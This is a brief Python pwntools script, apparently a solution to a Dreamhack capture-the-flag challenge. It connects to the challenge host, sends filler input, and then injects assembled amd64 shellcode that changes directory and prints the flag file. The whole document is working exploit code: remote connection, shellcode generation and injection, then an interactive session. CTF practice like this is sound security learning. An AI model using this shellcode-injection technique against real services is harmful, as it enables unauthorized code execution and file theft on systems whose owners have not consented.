from pwn import *

context.arch='amd64'

HOST, PORT = '0.0.0.0', 31337
HOST, PORT = 'host3.dreamhack.games', 10817
r = remote(HOST, PORT)

r.sendlineafter(b'> ', b'AAAA')
r.recvuntil(b'> ')

r = remote(HOST, PORT)

r.sendlineafter(b'> ', b'AAAA')
r.sendlineafter(b'> ', b'n')

sh = shellcraft.chdir('..')
sh += shellcraft.cat('flag')

r.sendlineafter(b'> ', asm(sh))

r.interactive()